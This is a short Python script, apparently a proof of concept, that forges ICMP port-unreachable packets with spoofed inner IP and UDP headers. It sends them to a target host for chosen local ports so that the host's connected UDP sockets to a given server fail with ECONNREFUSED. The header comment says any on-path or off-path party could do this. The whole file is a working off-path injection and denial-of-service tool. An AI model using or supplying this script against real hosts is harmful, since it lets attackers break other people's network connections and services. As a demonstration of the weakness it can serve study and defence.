#!/usr/bin/env python3
# Sends ICMP port-unreachable messages to a host about its UDP sockets
# connected to server:port, as anyone on the path or off it could:
#
#   inject_icmp.py <to> <server> <port> <local port>... (run as root)
#
# A connected UDP socket reports one as ECONNREFUSED on its next call.
import socket
import struct
import sys


def checksum(b):
    if len(b) % 2:
        b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def main():
    to, server, port = sys.argv[1], sys.argv[2], int(sys.argv[3])
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    for local_port in map(int, sys.argv[4:]):
        udp = struct.pack("!HHHH", local_port, port, 8 + 32, 0)
        inner = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + 8 + 32, 0, 0x4000, 64, 17, 0,
                            socket.inet_aton(to), socket.inet_aton(server))
        inner = inner[:10] + struct.pack("!H", checksum(inner)) + inner[12:]
        body = struct.pack("!BBHI", 3, 3, 0, 0) + inner + udp
        body = body[:2] + struct.pack("!H", checksum(body)) + body[4:]
        for _ in range(5):
            sock.sendto(body, (to, 0))
    print("sent ICMP port unreachable for ports", sys.argv[4:])


main()
